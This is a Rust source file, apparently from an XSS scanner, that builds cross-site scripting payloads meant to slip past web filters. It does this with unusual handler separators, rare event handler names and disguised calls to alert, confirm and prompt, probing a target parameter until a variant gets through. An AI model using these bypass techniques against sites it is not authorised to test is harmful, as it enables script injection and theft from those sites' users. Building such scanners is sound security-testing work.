//! Makes a payload of parts that a filter lets through one by one.
//!
//! The catalog has each call in a few tags, each tag with a few handlers, and a space in
//! front of nearly all of them. A filter with a rule for each of these refuses all of it,
//! although `<details/open/ontoggle=confirm(1)>` has nothing in it that a rule knows. So
//! once the elements are known that it lets through, one of them is asked for with a
//! harmless handler, written in other ways and by other names. What comes back is sent with
//! every call.

use super::*;
use crate::payload::synthesis::{JS_FUNCS, REFERENCE_CALL};
use crate::scanning::markers::{close_marker, open_marker};

/// How `{H}`, a handler, may follow the name of a tag. The first is how the catalog has it.
const FORMS: &[&str] = &[
    " {H}=",
    "/{H}=",
    "\n{H}=",
    "\x0c{H}=",
    " {H} =",
    "/{H}\n=",
    " x=''{H}=",
];

/// Handlers of any element. A filter knows the first ones, if it has a list of names.
const NAMES: &[&str] = &[
    "onmouseover",
    "onclick",
    "onpointerenter",
    "onpointerrawupdate",
    "onwheel",
    "onauxclick",
    "onbeforexrselect",
];

/// Calls that the first ones of [`JS_FUNCS`] are not enough for.
const CALLS: &[&str] = &[
    "confirm(1)",
    "prompt`1`",
    REFERENCE_CALL,
    "(0,alert)(1)",
    "[2].find(alert)",
];

/// A start tag up to the value of its handler.
fn start_of(tag: &str, form: &str, name: &str) -> String {
    // Opens on its own.
    let open = match tag {
        "details" => format!("{}open", &form[..1]),
        _ => String::new(),
    };
    format!("<{tag}{open}{}", form.replace("{H}", name))
}

/// The starts to ask for: first each part on its own, then what is left.
fn starts(tag: &str) -> [Vec<String>; 2] {
    let own = (tag == "details").then_some("ontoggle");
    let names: Vec<&str> = own.into_iter().chain(NAMES.iter().copied()).collect();
    let is_first = |(form, name): &(usize, usize)| *form == 0 || *name == 0;
    let all = (0..FORMS.len()).flat_map(|form| (0..names.len()).map(move |name| (form, name)));
    let (first, rest): (Vec<_>, Vec<_>) = all.partition(is_first);
    // Another way to write it, with two of the rarer names.
    let rest = rest.into_iter().filter(|(_, name)| (3..5).contains(name));
    let write = |(form, name): (usize, usize)| start_of(tag, FORMS[form], names[name]);
    [
        first.into_iter().map(write).collect(),
        rest.map(write).collect(),
    ]
}

/// `start` with every call.
fn payloads(start: &str, closer: &str) -> Vec<String> {
    let calls = JS_FUNCS.iter().chain(CALLS);
    calls
        .map(|call| format!("{closer}{start}{call}>x"))
        .collect()
}

impl ScanWorkerCtx {
    /// Payloads for `tag`, which the filter of `param` lets through behind `closer`. None if
    /// it refuses every handler.
    pub(super) async fn compose(
        &self,
        param: &Param,
        tag: &str,
        closer: &str,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> Vec<Payload> {
        for starts in starts(tag) {
            for starts in starts.chunks(self.request_concurrency()) {
                if self.cancelled() {
                    return Vec::new();
                }
                let asked = starts.iter().map(|start| async move {
                    let question = format!("{}{start}1>{}", open_marker(), close_marker());
                    let page = self.page_for(param, question.clone(), waf_streak).await;
                    page.contains(&question)
                });
                let answers = futures::future::join_all(asked).await;
                if let Some(at) = answers.iter().position(|passes| *passes) {
                    crate::dbg_log!("param {}: {:?} comes through", param.name, starts[at]);
                    let made = payloads(&starts[at], closer);
                    let made = crate::scanning::xss_common::apply_custom_alert_substitution(
                        made, &self.args,
                    );
                    return made.into_iter().map(Payload::new).collect();
                }
            }
        }
        Vec::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_way_to_write_a_handler_runs() {
        use crate::scanning::check_dom_verification::classify_dom_evidence;
        for tag in ["details", "b", "xss"] {
            for start in starts(tag).concat() {
                for payload in payloads(&start, "") {
                    let page = format!("<!doctype html><p>{payload}</p>");
                    assert!(
                        classify_dom_evidence(&payload, &page).is_some(),
                        "{payload:?}"
                    );
                }
            }
        }
    }

    #[test]
    fn the_first_questions_change_one_part_only() {
        let [first, rest] = starts("details");
        assert_eq!(first[0], "<details open ontoggle=");
        assert!(first.contains(&"<details/open/ontoggle=".to_string()));
        assert!(first.contains(&"<details open onclick=".to_string()));
        assert!(!first.contains(&"<details/open/onclick=".to_string()));
        assert!(rest.contains(&"<details/open/onpointerenter=".to_string()));
        assert!(first.len() + rest.len() <= 32);
    }
}
